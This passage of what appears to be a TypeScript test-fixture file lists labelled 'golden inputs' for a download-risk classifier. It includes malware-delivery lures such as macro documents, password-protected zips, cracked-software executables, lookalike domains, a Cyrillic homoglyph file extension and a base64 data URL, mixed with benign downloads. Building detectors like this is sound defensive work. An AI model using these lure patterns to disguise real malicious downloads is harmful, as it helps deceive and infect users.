  ['docm', DL('Salary_Review.docm', 'https://files.example.net/Salary_Review.docm')],
  ['password zip', DL('Invoice_password_2026.zip', 'https://files.example.net/Invoice.zip')],
  ['crack', DL('Photoshop_2026_crack_keygen.exe', 'https://downloads.example.test/ps.exe')],
  ['lure name', DL('Urgent_Payment_Invoice.exe', 'https://files.example.net/u.exe')],
  ['http executable', DL('setup.exe', 'http://downloads.example.org/setup.exe')],
  ['data url', DL('payload.exe', 'data:application/octet-stream;base64,TVqQAAMAAAAEAAAA')],
  ['blob url', DL('invoice.zip', 'blob:https://www.example.com/1234-5678')],
  ['dropbox exe', DL('Setup.exe', 'https://www.dropbox.com/s/abc/Setup.exe?dl=1')],
  ['github release', DL('tool-v1.2.0-windows-amd64.zip', 'https://github.com/example/tool/releases/download/v1.2.0/tool-v1.2.0-windows-amd64.zip')],
  ['msi from lookalike', DL('TeamViewer_Setup.msi', 'https://teamviewer-download.example/TeamViewer_Setup.msi')],
  ['dmg', DL('Slack-4.41.0.dmg', 'https://downloads.slack-edge.com/desktop-releases/mac/Slack-4.41.0.dmg')],
  ['fake dmg', DL('Slack.dmg', 'https://slack-app.example/Slack.dmg', { referrer: 'https://www.bing.com/aclick?ld=e8' })],
  ['cyrillic lookalike extension', DL(`photo.${ch(0x435)}xe`, 'https://files.example.net/p')],
  ['torrent', DL('movie.torrent', 'https://www.example.org/movie.torrent')],
  ['csv', DL('export.csv', 'https://app.example.com/export.csv')],
];
DOWNLOADS.forEach(([label, input]) => add('download', label, input));

/** All extra golden inputs. */
export const EXTRA_INPUTS: readonly ExtraInput[] = out;
